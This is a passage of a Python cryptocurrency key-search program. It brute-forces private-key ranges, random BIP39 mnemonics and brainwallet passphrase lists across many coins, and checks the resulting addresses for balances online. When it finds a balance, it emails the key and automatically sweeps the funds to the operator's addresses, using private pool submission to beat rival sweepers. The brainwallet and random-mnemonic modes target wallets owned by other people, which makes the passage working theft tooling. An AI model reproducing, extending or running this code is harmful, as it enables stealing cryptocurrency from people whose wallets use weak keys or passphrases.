    except Exception as e:
        print(f"  [sweep] Tron: invalid destination address '{dest}': {e}", flush=True)
        return
    try:
        if coin == "USDT":
            usdt = tron_usdt_balance(owner_b58)
            if usdt <= 0:
                print("  [sweep] USDT: balance already 0 - nothing to sweep.", flush=True)
                return
            amount = usdt - int(usdt * SWEEP_RESERVE_PCT)
            if amount <= 0:
                print("  [sweep] USDT: balance too small - nothing to sweep.", flush=True)
                return
            param = dest_hex[2:].rjust(64, "0") + f"{amount:064x}"
            resp = tron_rpc_post("/wallet/triggersmartcontract", {
                "owner_address": owner_hex, "contract_address": tron_addr_hex(TRON_USDT_CONTRACT),
                "function_selector": "transfer(address,uint256)", "parameter": param,
                "fee_limit": TRON_FEE_LIMIT, "call_value": 0, "visible": False,
            })
            tx = resp.get("transaction")
            if not tx:
                print(f"  [sweep] USDT: could not build the transaction: {resp}", flush=True)
                print("  [sweep] USDT: note - a zero-TRX account cannot pay the fee for a token "
                      "transfer; it needs a small amount of TRX sent in from elsewhere first.",
                      flush=True)
                return
        else:
            acct = tron_rpc_post("/wallet/getaccount", {"address": owner_hex, "visible": False})
            balance = acct.get("balance", 0)
            amount = balance - int(balance * SWEEP_RESERVE_PCT) - TRON_NATIVE_FEE_BUFFER
            if amount <= 0:
                print("  [sweep] TRX: balance too small - nothing to sweep.", flush=True)
                return
            tx = tron_rpc_post("/wallet/createtransaction", {
                "owner_address": owner_hex, "to_address": dest_hex,
                "amount": amount, "visible": False,
            })
            if "txID" not in tx:
                print(f"  [sweep] TRX: could not build the transaction: {tx}", flush=True)
                return
        tx["signature"] = [tron_sign(secret_int, tx["txID"])]
        bresp = tron_rpc_post("/wallet/broadcasttransaction", tx)
        if not bresp.get("result"):
            print(f"  [sweep] {coin}: broadcast rejected: {bresp.get('message', bresp)}", flush=True)
            return
    except Exception as e:
        print(f"  [sweep] {coin}: failed ({e})", flush=True)
        return

    txid = tx["txID"]
    print(f"  [sweep] {coin}: broadcast {txid}", flush=True)
    deadline = time.time() + SWEEP_BUMP_AFTER * 2     # Tron confirms in a few seconds normally
    while time.time() < deadline:
        time.sleep(min(SWEEP_POLL_SECONDS, max(1, deadline - time.time())))
        try:
            info = tron_rpc_post("/wallet/gettransactioninfobyid", {"value": txid})
        except Exception:
            info = {}
        if info.get("blockNumber"):
            # Being included in a block only means the TRANSACTION was accepted - for a smart
            # contract call (USDT/TRC20), that's NOT the same as the transfer itself having
            # succeeded: receipt.result can be e.g. "OUT_OF_ENERGY" or "REVERT" even though
            # the transaction is in a block. A plain TRX transfer has no contract to revert,
            # so it's confirmed as soon as it's in a block - only USDT needs this extra check,
            # and ABSENCE of a receipt.result is NOT proof of success either: it's treated the
            # same as "not confirmed yet" (keep polling), never silently reported as success.
            if coin != "USDT":
                print(f"  [sweep] {coin}: confirmed.", flush=True)
                return
            result = (info.get("receipt") or {}).get("result")
            if result == "SUCCESS":
                print(f"  [sweep] {coin}: confirmed.", flush=True)
                return
            if result:
                print(f"  [sweep] {coin}: transaction {txid} is in a block but the USDT "
                      f"transfer itself FAILED ({result}) - the funds were NOT moved. "
                      f"Check it manually.", flush=True)
                return
            # blockNumber present but no receipt.result yet - not proven either way, keep polling
    print(f"  [sweep] {coin}: still not confirmed (or confirmed but its execution result "
          f"couldn't be verified). Tron has no fee-bump mechanism for this - check {txid} "
          f"manually.", flush=True)


# ----- orchestration: pause the scan, sweep, resume -----
SCAN_PAUSED = threading.Event()
_SWEEP_LOCK = threading.Lock()
# True while searching range1.txt (run_random); False while searching range.txt (run_step).
# By request: Slipstream's private pool is for range.txt finds ONLY - a BTC key found while
# searching range1.txt is always swept the normal (public) way instead, regardless of its
# bit length (a range1.txt search can land on keys the same size as the puzzle series too,
# so bit length alone can't tell the two apart - this flag is the actual, explicit signal).
IN_RANDOM_SEARCH = False


def _sweep_dest_is_source(coin: str, secret_int: int, dest: str) -> bool:
    """TRUE = the configured destination address is one of the addresses the FOUND key
    itself derives (any format of that coin). Sweeping to the source address would just
    move the funds in a circle (and in a fee war, burn them for nothing), so sweep_and_wait
    refuses to start in that case - before the war/transaction is ever built."""
    d = (dest or "").strip()
    if not d:
        return False
    d_cmp = d.lower()
    pub = PublicKey.from_secret(secret_int.to_bytes(32, "big"))
    pc, pu = pub.format(compressed=True), pub.format(compressed=False)
    hc, hu, he = hash160(pc), hash160(pu), eth_hash(pu)
    cand = set()
    if coin == "BTC":
        cand |= {b58check_encode(0x00, hc), b58check_encode(0x00, hu),
                 segwit_addr_encode("bc", 0, hc),
                 b58check_encode(_NESTED_SEGWIT_VERSION.get("BTC", 0x05), ltc_p2sh_hash(hc))}
    elif coin == "LTC":
        ver = next(v for n, _p, v, _s in P2PKH_COINS if n == "LTC")
        cand |= {b58check_encode(ver, hc), b58check_encode(ver, hu),
                 segwit_addr_encode("ltc", 0, hc),
                 b58check_encode(_NESTED_SEGWIT_VERSION.get("LTC", 0x32), ltc_p2sh_hash(hc))}
    elif coin in ("DOGE", "DASH"):
        ver = next(v for n, _p, v, _s in P2PKH_COINS if n == coin)
        cand |= {b58check_encode(ver, hc), b58check_encode(ver, hu)}
    elif coin == "BCH":
        for h in (hc, hu):
            a = cashaddr_encode(h)
            cand.add(a)
            cand.add(a.split(":", 1)[-1])       # with and without the "bitcoincash:" prefix
    elif coin == "ETH" or coin in EVM_EXTRA_CHAINS:
        cand.add("0x" + he.hex())
        cand.add(he.hex())
    elif coin in ("TRX", "USDT"):
        cand.add(b58check_encode(0x41, he))
    return d_cmp in {c.lower() for c in cand}


def sweep_and_wait(coin: str, secret_int: int, label: str, private: bool = False) -> None:
    """Pauses the scan, sweeps `coin` to SWEEP_ADDRESSES[coin], waits for it to resolve,
    resumes. For an EVM_EXTRA_CHAINS coin (BNB/MATIC/AVAX/FTM/ARB/OP) with no destination of
    its own set, falls back to SWEEP_ADDRESSES["ETH"] (same address works on every EVM chain).
    SAFETY: refuses to start if the destination is the SAME address that holds the funds
    (any format of the same key) - a sweep to itself (or a fee war against itself) is
    pointless and only burns money. The full key is still emailed / saved as usual."""
    if not SWEEP_ENABLED:
        return
    # A sweep call means a REAL balance is on (or a target matched by) one format - per the
    # owner's rule, ALL other formats/coins of this key get their online check too (deduped
    # per key in _online_key_full_check; runs in the background, never blocks the sweep).
    _online_key_full_check(secret_int, f"sweep of {coin} [{label[:90]}]")
    # BTC_SH/LTC_SH (P2SH-P2WPKH, '3.../M...') target-file matches are real finds of the
    # underlying BTC/LTC key - route them to the same destination/sweep as that coin, instead
    # of a separate (and previously nonexistent) "BTC_SH"/"LTC_SH" entry.
    base_coin = coin[:-3] if coin.endswith("_SH") else coin
    dest_key = "TRX" if coin == "USDT" else base_coin
    dest = SWEEP_ADDRESSES.get(dest_key, "")
    fallback_note = ""
    if not dest and coin in EVM_EXTRA_CHAINS:
        dest = SWEEP_ADDRESSES.get("ETH", "")
        fallback_note = " (using SWEEP_ADDRESSES[\"ETH\"] - none set for " + coin + ")"
    if not dest:
        print(f"  [sweep] no SWEEP_ADDRESSES[\"{dest_key}\"] configured - leaving the funds "
              f"where they are.", flush=True)
        return
    if _sweep_dest_is_source(base_coin, secret_int, dest):
        print(f"  [sweep] REFUSED: the {coin} destination {dest} is the SAME address that "
              f"holds the funds (sweeping to itself is pointless). Fix sweep_config.json - "
              f"the full key is in the email / found.txt.", flush=True)
        return
    if not _SWEEP_LOCK.acquire(blocking=True, timeout=600):
        # Another sweep is still running after 10 minutes (extremely rare). The email with
        # the FULL key has already been sent, so nothing is lost - but say it out loud.
        print(f"  [sweep] another sweep is STILL in progress after 600s - {coin} was NOT "
              f"swept automatically. The full key is in the email / found.txt - sweep it "
              f"manually from any wallet.", flush=True)
        return
    SCAN_PAUSED.set()
    try:
        print(f"\n*** Balance found on {coin} (key {secret_int:064x}, range [{label}]). "
              f"Pausing the scan and sweeping to {dest}{fallback_note} ... ***", flush=True)
        if base_coin == "BTC" and BTC_PRIVATE_SUBMIT and not IN_RANDOM_SEARCH:
            try:
                _sweep_btc_private(secret_int, dest)
            except Exception as pe:
                print(f"  [sweep] Private Slipstream submission failed: {pe}. Falling back to multi-node public UTXO sweep...", flush=True)
                _sweep_utxo("BTC", secret_int, dest)
        elif coin in ("BCH", "DASH", "DOGE", "LTC", "BTC", "BTC_SH", "LTC_SH"):
            _sweep_utxo(base_coin, secret_int, dest)
        elif coin == "ETH":
            _sweep_eth(secret_int, dest)
        elif coin == "TRX" and private:
            _sweep_tron("USDT", secret_int, dest)          # full match: token first (needs the
            _sweep_tron("TRX", secret_int, dest)           # TRX for its fee), then the TRX
        elif coin in ("TRX", "USDT"):
            _sweep_tron(coin, secret_int, dest)
        elif coin in EVM_EXTRA_CHAINS:
            rpc_url, _unit, chain_id = EVM_EXTRA_CHAINS[coin]
            _sweep_evm(coin, rpc_url, chain_id, secret_int, dest)
        else:
            print(f"  [sweep] sweeping is not implemented for {coin}.", flush=True)
    except Exception as e:
        print(f"  [sweep] FAILED: {e}. Leaving the funds; you may need to sweep manually.",
              flush=True)
    finally:
        SCAN_PAUSED.clear()
        _SWEEP_LOCK.release()
        print("*** Resuming the scan. ***\n", flush=True)


def run_step(targets, ranges, idx, step, done0, launch_stats):
    """One step (window) of one range, with progress saving. Returns ('stop'|'ok', next_state)"""
    global IN_RANDOM_SEARCH
    IN_RANDOM_SEARCH = False           # any BTC find from here on uses Slipstream (range.txt)
    label, start, end = ranges[idx]
    C, i0, up_count, down_count = step_layout(start, end, step)
    total = up_count + down_count
    nxt_idx, nxt_step = next_state_after(ranges, idx, step)

    if total == 0 or done0 >= total:
        save_state(nxt_idx, nxt_step, 0, ranges)
        return "ok", (nxt_idx, nxt_step, 0)

    low = max(start, C - (i0 + down_count) * PAGE_SIZE)
    high = min(end, C + (i0 + up_count) * PAGE_SIZE - 1)
    print(f"\n=== Range [{label}] | step {step + 1} ===")
    print(f"Center point ({CENTER_PERCENT:g}%): {C:x}")
    print(f"Window: {low:x} to {high:x}")
    print(f"{down_count:,} pages below + {up_count:,} pages above = {total:,} pages "
          f"({total * PAGE_SIZE:,} keys)"
          + (f" | resuming from page {done0:,}" if done0 else ""))

    if SHOW_MODE == "first" and done0 == 0:
        if down_count:
            show_page("First page below the center point", *next(down_pages(start, end, C, i0, 1)))
        if up_count:
            show_page("First page above the center point", *next(up_pages(start, end, C, i0, 1)))

    workers = worker_count()
    initargs = (targets, SHOW_MODE == "all")
    pool = None
    if workers == 1:
        _init_worker(*initargs)                     # single core: no Pool
    else:
        pool = mp.Pool(workers, initializer=_init_worker, initargs=initargs)

    progress = {"item": None}
    stop_event = threading.Event()
    if ONLINE_CHECK:
        threading.Thread(target=online_sampler, args=(progress, stop_event),
                         daemon=True).start()

    pages = islice(interleaved_pages(start, end, C, i0, up_count, down_count),
                   done0, None)
    done = done0
    stopped = False
    last_print = time.time()

    try:
        while not stopped:
            while SCAN_PAUSED.is_set():                 # an online-thread sweep is in progress
                time.sleep(1)
            chunk = [(label, a, b) for a, b in islice(pages, CHUNK_PAGES)]
            if not chunk:
                break
            progress["item"] = chunk[0]
            results = (pool.imap_unordered(scan_page, chunk, chunksize=16)
                       if pool else map(scan_page, chunk))

            for j, hits in enumerate(results):
                progress["item"] = chunk[min(j, len(chunk) - 1)]
                if process_hits(hits):
                    stopped = True
                if stopped:
                    break

                launch_stats["pages"] += 1
                now = time.time()
                if now - last_print >= PROGRESS_SECONDS:
                    last_print = now
                    rate = launch_stats["pages"] * PAGE_SIZE / (now - launch_stats["t0"])
                    left = (total - (done + j + 1)) * PAGE_SIZE
                    print(f"  {done + j + 1:,}/{total:,} pages "
                          f"({(done + j + 1) / total * 100:.1f}%) | {rate:,.0f} keys/sec | "
                          f"remaining for this range: {fmt_duration(left / rate)}", flush=True)

            if stopped:
                break
            done += len(chunk)
            save_state(idx, step, done, ranges)    # save progress after every chunk
    finally:
        stop_event.set()
        if pool is not None:
            pool.terminate()

    if stopped:
        print("Search stopped (full match).")
        return "stop", (idx, step, done)

    save_state(nxt_idx, nxt_step, 0, ranges)
    rate = launch_stats["pages"] * PAGE_SIZE / (time.time() - launch_stats["t0"])
    print(f"Finished range [{label}] | average {rate:,.0f} keys/sec.")
    if ONLINE_CHECK and SHOW_ONLINE_STATS:
        print(f"Online check so far: {ONLINE_STATS['checked']} addresses checked, "
              f"{ONLINE_STATS['errors']} errors, {ONLINE_STATS['hits']} with balance")
    remaining = len(ranges) - nxt_idx
    if remaining > 0 and MAX_STEPS_PER_RANGE:
        eta = remaining * MAX_STEPS_PER_RANGE * total * PAGE_SIZE / rate
        print(f"Ranges remaining: {remaining} | estimated time to finish all: {fmt_duration(eta)}")
    return "ok", (nxt_idx, nxt_step, 0)


_SEEN_MATCHES = set()


def process_hits(hits) -> bool:
    """Print and save the hits of one page. Returns True only if the search should stop."""
    stop = False
    for kind, lb, k, addr, tgt, atype in hits:
        if kind == "EXACT":
            if (k, atype) in _SEEN_MATCHES:             # same key found again (random search)
                continue
            _SEEN_MATCHES.add((k, atype))
            if len(_SEEN_MATCHES) > 100_000:            # year-long run: keep the set bounded
                _SEEN_MATCHES.clear()
                _SEEN_MATCHES.add((k, atype))

            # Derive all Bitcoin address formats and WIF keys
            kb = k.to_bytes(32, "big")
            pub = PublicKey.from_secret(kb)
            hc = hash160(pub.format(compressed=True))
            hu = hash160(pub.format(compressed=False))
            he = eth_hash(pub.format(compressed=False))

            addr_comp = b58check_encode(0x00, hc)
            addr_uncomp = b58check_encode(0x00, hu)
            addr_segwit = segwit_addr_encode("bc", 0, hc)
            addr_nested = b58check_encode(0x05, ltc_p2sh_hash(hc))
            wif_comp = privkey_to_wif(k, compressed=True)
            wif_uncomp = privkey_to_wif(k, compressed=False)
            addr_eth = to_checksum_address("0x" + he.hex())
            addr_trx = b58check_encode(0x41, he)

            banner = [
                "=" * 75,
                f"*** FULL MATCH FOUND! Range [{lb}] ***",
                f"Matched Target:              {addr} ({atype})",
                f"Private Key (HEX):           {k:064x}",
                f"WIF Key (Compressed):        {wif_comp}",
                f"WIF Key (Uncompressed):      {wif_uncomp}",
                f"BTC Legacy (Compressed):     {addr_comp}",
                f"BTC Legacy (Uncompressed):   {addr_uncomp}",
                f"BTC Native SegWit (bc1q...): {addr_segwit}",
                f"BTC Nested SegWit (3...):    {addr_nested}",
                f"ETH/EVM Address:             {addr_eth}",
                f"TRX/Tron Address:            {addr_trx}",
                "=" * 75,
            ]
            full_msg = chr(10).join(banner)
            print(chr(10) + full_msg + chr(10), flush=True)

            with open(FOUND_FILE, "a", encoding="utf-8") as f:
                f.write(full_msg + chr(10) + chr(10))

            # Send URGENT email with the full match details
            send_match_email(full_msg)

            sweep_and_wait(atype.split()[0], k, lb, private=True)
            if STOP_ON_MATCH:
                stop = True
        else:
            msg = (f"range [{lb}] | key {k:064x} | address ({atype}) {addr} | "
                   f"target {tgt}")
            print("Prefix match:", msg, flush=True)
            with open(PREFIX_FILE, "a", encoding="utf-8") as f:
                f.write(msg + chr(10))
    return stop


def random_pages(rranges):
    """Endless stream of random pages; every range of range1.txt is equally likely"""
    rng = random.SystemRandom()
    while True:
        label, start, end = rranges[rng.randrange(len(rranges))]
        if end - start + 1 <= PAGE_SIZE:
            yield label, start, end
        else:
            a = rng.randint(start, end - PAGE_SIZE + 1)
            yield label, a, a + PAGE_SIZE - 1


def run_random(targets, rranges):
    """Random search in range1.txt: no limit, until a full match or Ctrl+C. Returns 'stop'|'ok'"""
    global IN_RANDOM_SEARCH
    IN_RANDOM_SEARCH = True            # any BTC find from here on sweeps the normal public way
    print("\n=== Random search (range1.txt) - no limit, press Ctrl+C to stop ===")
    for lb, a, b in rranges:
        print(f"  [{lb}]: {a:x} to {b:x}")

    workers = worker_count()
    initargs = (targets, SHOW_MODE == "all")
    pool = None
    if workers == 1:
        _init_worker(*initargs)
    else:
        pool = mp.Pool(workers, initializer=_init_worker, initargs=initargs)

    progress = {"item": None}
    stop_event = threading.Event()
    if ONLINE_CHECK:
        threading.Thread(target=online_sampler, args=(progress, stop_event),
                         daemon=True).start()

    pages = random_pages(rranges)
    keys = 0
    t0 = last_print = time.time()
    stopped = False
    try:
        while not stopped:
            while SCAN_PAUSED.is_set():                 # an online-thread sweep is in progress
                time.sleep(1)
            chunk = list(islice(pages, CHUNK_PAGES))
            progress["item"] = chunk[0]
            results = (pool.imap_unordered(scan_page, chunk, chunksize=16)
                       if pool else map(scan_page, chunk))
            for j, hits in enumerate(results):
                progress["item"] = chunk[min(j, len(chunk) - 1)]
                if process_hits(hits):
                    stopped = True
                    break
                keys += PAGE_SIZE
                now = time.time()
                if now - last_print >= PROGRESS_SECONDS:
                    last_print = now
                    print(f"  random search: {keys:,} keys scanned | "
                          f"{keys / (now - t0):,.0f} keys/sec | "
                          f"running for {fmt_duration(now - t0)}", flush=True)
    finally:
        stop_event.set()
        if pool is not None:
            pool.terminate()

    if stopped:
        print("Search stopped (full match).")
        return "stop"
    return "ok"


def prompt_center_percent(val: str = None) -> None:
    """Sets or asks for center-point percent. If val is provided, sets it without prompt."""
    global CENTER_PERCENT
    if val is not None and str(val).strip():
        raw = str(val).strip()
    else:
        if not sys.stdin.isatty():
            return
        try:
            raw = input(f"Center point percent [{CENTER_PERCENT:g}]: ").strip()
        except (EOFError, OSError):
            return
        if not raw:
            return
    raw = normalize_digits(raw)
    if any(sep in raw for sep in ('-', ':', 'to', '..')):
        parts = [p.replace('%', '').strip() for p in re.split(r'\s*(?:to|\.\.|-|:)\s*', raw) if p.strip()]
        if len(parts) >= 2:
            try:
                p1, p2 = float(parts[0]), float(parts[1])
                pct = (p1 + p2) / 2.0
                print(f"Range detected ({p1:g}% - {p2:g}%). Setting center point to midpoint: {pct:g}%")
            except Exception:
                print(f"Not a valid number or range - keeping {CENTER_PERCENT:g}%.")
                return
        else:
            print(f"Not a number - keeping {CENTER_PERCENT:g}%.")
            return
    else:
        try:
            pct = float(raw.replace('%', '').strip())
        except ValueError:
            print(f"Not a number - keeping {CENTER_PERCENT:g}%.")
            return
    if 0 < pct <= 1.0:
        pct *= 100
    if not (0 < pct < 100):
        print(f"Must be between 0 and 100 - keeping {CENTER_PERCENT:g}%.")
        return
    CENTER_PERCENT = pct
    print(f"Center point percent set to {CENTER_PERCENT:g}%")



# ------------------------- Automatic BIP39 address scan -------------------------
BIP39_WORDLIST_FILE = "bip39_english.txt"
BIP39_WORDLIST_URLS = [
    "https://raw.githubusercontent.com/bitcoin/bips/master/bip-0039/english.txt",
    "https://raw.githubusercontent.com/trezor/python-mnemonic/master/src/mnemonic/wordlist/english.txt"
]


class Bip39Generator:
    """Standalone BIP39 mnemonic generator & validator.
    Loads wordlist from local 'bip39_english.txt' or fetches official 2048-word list from GitHub."""
    def __init__(self, words_list: list = None):
        if words_list:
            self.wordlist = words_list
        else:
            self.wordlist = self._load_wordlist()
        self.word_to_idx = {w: i for i, w in enumerate(self.wordlist)}

    @staticmethod
    def _load_wordlist() -> list:
        try:
            from mnemonic import Mnemonic
            return Mnemonic("english").wordlist
        except Exception:
            pass
        if os.path.isfile(BIP39_WORDLIST_FILE):
            try:
                with open(BIP39_WORDLIST_FILE, "r", encoding="utf-8") as f:
                    words = [w.strip() for w in f if w.strip()]
                if len(words) == 2048:
                    return words
            except Exception:
                pass
        for u in BIP39_WORDLIST_URLS:
            try:
                req = urllib.request.Request(u, headers={"User-Agent": "Mozilla/5.0"})
                with urllib.request.urlopen(req, timeout=10) as resp:
                    raw_text = resp.read().decode("utf-8")
                    words = [w.strip() for w in raw_text.splitlines() if w.strip()]
                    if len(words) == 2048:
                        try:
                            with open(BIP39_WORDLIST_FILE, "w", encoding="utf-8") as f:
                                for w in words:
                                    f.write(w + chr(10))
                        except Exception:
                            pass
                        return words
            except Exception:
                continue
        raise RuntimeError("امکان بارگذاری کلمات BIP39 وجود ندارد. لطفاً پکیج را با دستور pip install mnemonic نصب کنید.")
    def to_mnemonic(self, entropy: bytes) -> str:
        """Entropy bytes -> mnemonic words. The entropy MUST be exactly 16 bytes (128 bits)
        for a 12-word mnemonic and MUST come from os.urandom() (the OS CSPRNG) - the owner
        requires every 12-word mnemonic to be produced exactly this way."""
        strength = len(entropy) * 8
        if strength not in (128, 160, 192, 224, 256):
            raise ValueError("entropy must be 16/20/24/28/32 bytes")
        entropy_hash = hashlib.sha256(entropy).digest()
        checksum_bits = strength // 32
        ent_int = int.from_bytes(entropy, "big")
        h_int = entropy_hash[0] >> (8 - checksum_bits)
        total_bits = (ent_int << checksum_bits) | h_int
        total_len = strength + checksum_bits
        words = []
        for i in range(total_len // 11 - 1, -1, -1):
            idx = (total_bits >> (i * 11)) & 0x7FF
            words.append(self.wordlist[idx])
        return " ".join(words)

    def generate(self, strength: int = 128) -> str:
        if strength in (12, 15, 18, 21, 24):
            strength = (strength * 32) // 3
        if strength not in (128, 160, 192, 224, 256):
            strength = 128
        return self.to_mnemonic(os.urandom(strength // 8))

    def check(self, mnemonic: str) -> bool:
        words = mnemonic.strip().split()
        if len(words) not in (12, 15, 18, 21, 24):
            return False
        indices = [self.word_to_idx.get(w) for w in words]
        if any(i is None for i in indices):
            return False
        total_len = len(words) * 11
        checksum_len = total_len // 33
        entropy_len = total_len - checksum_len
        total_bits = 0
        for idx in indices:
            total_bits = (total_bits << 11) | idx
        entropy_int = total_bits >> checksum_len
        checksum_int = total_bits & ((1 << checksum_len) - 1)
        entropy_bytes = entropy_int.to_bytes(entropy_len // 8, "big")
        h = hashlib.sha256(entropy_bytes).digest()
        expected_checksum = h[0] >> (8 - checksum_len)
        return checksum_int == expected_checksum

    def validate(self, mnemonic: str) -> bool:
        return self.check(mnemonic)


def _bip39_master_key_auto(mnemonic: str, passphrase: str = ""):
    """BIP39 PBKDF2 seed -> BIP32 master private key and chain code."""
    import hmac
    import unicodedata
    phrase = " ".join(unicodedata.normalize("NFKD", mnemonic).strip().split())
    salt = "mnemonic" + unicodedata.normalize("NFKD", passphrase)
    seed = hashlib.pbkdf2_hmac("sha512", phrase.encode("utf-8"),
                               salt.encode("utf-8"), 2048, dklen=64)
    digest = hmac.new(b"Bitcoin seed", seed, hashlib.sha512).digest()
    key = int.from_bytes(digest[:32], "big")
    if not 1 <= key < SECP256K1_N:
        raise ValueError("Invalid BIP32 master key")
    return key, digest[32:]


def _bip32_child_auto(parent_key: int, chain_code: bytes, index: int):
    import hmac
    if not 0 <= index <= 0xFFFFFFFF:
        raise ValueError("BIP32 child index out of range")
    if index & 0x80000000:
        data = b"\x00" + parent_key.to_bytes(32, "big") + index.to_bytes(4, "big")
    else:
        pub = PublicKey.from_secret(parent_key.to_bytes(32, "big")).format(compressed=True)
        data = pub + index.to_bytes(4, "big")
    digest = hmac.new(chain_code, data, hashlib.sha512).digest()
    left = int.from_bytes(digest[:32], "big")
    if left >= SECP256K1_N:
        raise ValueError("Invalid BIP32 child; advance to next index")
    child = (left + parent_key) % SECP256K1_N
    if child == 0:
        raise ValueError("Invalid BIP32 child; advance to next index")
    return child, digest[32:]


def _bip32_derive_auto(mnemonic: str, account_path: str = "m/44'/0'/0'/0"):
    key, chain = _bip39_master_key_auto(mnemonic)
    parts = account_path.split("/")
    if not parts or parts[0] != "m":
        raise ValueError("Derivation path must start with m")
    for part in parts[1:]:
        hardened = part.endswith(("'", "h", "H"))
        number = part[:-1] if hardened else part
        index = int(number)
        if not 0 <= index < 0x80000000:
            raise ValueError("Invalid derivation index")
        key, chain = _bip32_child_auto(
            key, chain, index | (0x80000000 if hardened else 0))
    return key, chain


BIP39_DEFAULT_COUNT = 50        # fast cycling of address indices per mnemonic

# Full BIP39 coin support across all standard derivation standards (BIP44, BIP49, BIP84)
BIP39_COINS = [
    ("BTC",  44, 0,   "p2pkh"),           # Legacy (1...)
    ("BTC",  49, 0,   "nested_segwit"),   # Nested SegWit (3...)
    ("BTC",  84, 0,   "native_segwit"),   # Native SegWit (bc1q...)
    ("LTC",  44, 2,   "p2pkh"),           # Litecoin Legacy (L...)
    ("LTC",  49, 2,   "nested_segwit"),   # Litecoin Nested (M...)
    ("LTC",  84, 2,   "native_segwit"),   # Litecoin Native (ltc1q...)
    ("DOGE", 44, 3,   "p2pkh"),           # Dogecoin (D...)
    ("DASH", 44, 5,   "p2pkh"),           # Dash (X...)
    ("BCH",  44, 145, "p2pkh"),           # Bitcoin Cash (CashAddr)
    ("ETH",  44, 60,  "eth"),             # Ethereum + EVM_EXTRA_CHAINS
    ("TRX",  44, 195, "trx"),             # Tron (T...)
]

BIP39_ONLINE_SCHEDULE = (
    # BTC gets FOUR online slots now: compressed (1...), uncompressed (1...), native
    # segwit (bc1q...) AND nested segwit (3...) - all checked online + offline (the old
    # "3... offline only" rule was removed by request).
    ["BTC", "BTC_NESTED", "BTC_UNCOMPRESSED", "BTC_BECH32", "LTC", "LTC_BECH32", "DASH", "DOGE", "BCH", "ETH", "TRX"]
    + list(EVM_EXTRA_CHAINS)
)

# ---------------- INTERLEAVED BRAINWALLET WINDOWS (per-mnemonic 60s slice) ----------------
# New flow requested for the 6-server deployment (1 GB RAM each, TWO folders per server:
# one runs the puzzle mode, one runs --bip39-auto):
#   generate 12 words (EXACTLY os.urandom(16) -> 128-bit CSPRNG entropy -> 12 words) ->
#   check them like before (offline + online) -> a BW_WINDOW_SECONDS window scanning
#   brainwallets.txt (the file name NEVER changes on any server), where EVERY passphrase is
#   checked OFFLINE first and then ALL currencies ONLINE (one wave of parallel requests per
#   BW_PASS_INTERVAL = 0.5s, each coin ALTERNATING between its first TWO APIs so no single
#   host gets hammered) -> after the minute, the NEXT mnemonic.
# BTC address formats (ALL of them get the online + offline double check):
#   - P2PKH compressed (1...)   : ONLINE + offline
#   - P2PKH uncompressed (1...) : ONLINE + offline
#   - Native segwit (bc1q...)   : ONLINE + offline
#   - Nested segwit (3...)      : ONLINE + offline (old "offline only" rule removed by request)
# PASSWORD-FILE WINDOWS (owner's rule, restored): when this machine has its own password
# file(s) (brainwallets.txt / brainwallets<sys_id>.txt / brainwallets_system<sys_id>.txt),
# the window scans ONLY those files - the shared GitHub cache and built-in words are used
# ONLY on machines with no password file at all. When the password file(s) finish BEFORE
# the 60s window is over, the window ends immediately and the scan moves to the NEXT
# 12-word mnemonic (never idles on an empty list). The cursor (bw_state.json) continues
# across mnemonics and restarts, so the next window resumes exactly where this one
# stopped (or starts a fresh pass when the file was completed) - balances change over
# time, so re-passes stay useful.
# SIZING (owner's numbers): offline ~2000 addresses/second, ~10 addresses per passphrase
# -> ~200 passphrases/second -> a 60s window consumes ~12,000 passphrases -> each of the
# 6 password files carries 12,000 UNIQUE passphrases (zero overlap between servers):
# online mode re-passes the file every ~100 windows (~2h), offline mode fills the whole
# 60s window exactly; faster hardware simply ends the window early (rule above).
BW_WINDOW_SECONDS = 60.0     # brainwallet window per 12-word mnemonic (seconds)
BW_PASS_INTERVAL = 0.5       # target seconds between ONLINE waves (owner's rule: "every
                             # 0.5s one online check"); the adaptive pace still backs off
                             # when an API blocks, so the real cadence can slow down
BW_OFFLINE_PPS = 200.0       # OFFLINE passphrases per second inside the window (owner's
                             # numbers: ~2000 addresses/s offline, ~10 addresses per
                             # passphrase -> 200 passphrases/s -> a 60s window consumes
                             # ~12,000 passphrases = exactly the size of each password
                             # file; faster hardware simply ends the window early)
BW_ONLINE_MAX_WAIT = 6.0     # max seconds to WAIT for one online wave before moving on
                             # (stragglers keep running in the background and still record)
BW_MAX_SWEEP_THREADS = 42    # hard cap of in-flight online-sweep threads (1 GB RAM safety)
BW_CURSOR_SAVE_EVERY = 25    # persist the resume cursor after this many passphrases
BW_ONLINE_SWEEP = [          # ALL currencies, checked online for EVERY passphrase:
    ("ETH", "eth"), ("TRX", "trx"),
    ("LTC", "compressed"), ("DOGE", "compressed"), ("DASH", "compressed"),
    ("BCH", "compressed"),
]
BW_BTC_FORMATS = [           # BTC formats of EVERY passphrase (owner's fixed list):
    ("BTC", "compressed"),      # 1... compressed   -> online + offline
    ("BTC", "uncompressed"),    # 1... uncompressed -> online + offline
    ("BTC", "segwit"),          # bc1q...            -> online + offline
    ("BTC", "nested"),          # 3... nested        -> online + offline (double check)
]
BW_SWEEP_STATE = {"live": 0}                       # in-flight online-sweep threads
_BW_SWEEP_LOCK = threading.Lock()
_bw_pace = {"interval": BW_PASS_INTERVAL}          # ADAPTIVE ONLINE-wave spacing: grows
                                                   # on API blocks, shrinks back when clean
_bw_wave_state = {"t": 0.0}                        # time of the last fired online wave


def _bw_sweep_one(coin: str, kind: str, k: int, label: str) -> None:
    """Online check of ONE coin/format inside a brainwallet sweep wave (runs in its own
    daemon thread; a slow/blocked API can never stall the window loop)."""
    try:
        _online_dispatch(coin, kind, k, label)
    except Exception:
        ONLINE_STATS["errors"] += 1
    finally:
        with _BW_SWEEP_LOCK:
            BW_SWEEP_STATE["live"] -= 1


def _bw_online_fire(k: int, label: str) -> None:
    """Fire the ALL-currency ONLINE wave for ONE passphrase - BTC 1... compressed +
    1... uncompressed + bc1q... + 3... nested plus LTC/DOGE/DASH/BCH/ETH/TRX (10 parallel
    requests) - in background daemon threads and return IMMEDIATELY. The offline scan is
    paced at BW_OFFLINE_PPS and must NEVER stall on a slow API: the wave threads record
    their own hits, and the in-flight cap protects the 1 GB servers from pile-up when
    APIs hang. The wave fires every BW_PASS_INTERVAL seconds (owner's rule: "every 0.5s
    one online check"), on the LATEST offline-checked passphrase."""
    if not ONLINE_CHECK:
        return
    with _BW_SWEEP_LOCK:
        if BW_SWEEP_STATE["live"] > BW_MAX_SWEEP_THREADS:
            return          # previous waves still in flight (APIs hanging): skip this wave
        BW_SWEEP_STATE["live"] += 1 + len(BW_BTC_FORMATS) + len(BW_ONLINE_SWEEP)
    for coin, kind in BW_BTC_FORMATS + BW_ONLINE_SWEEP:
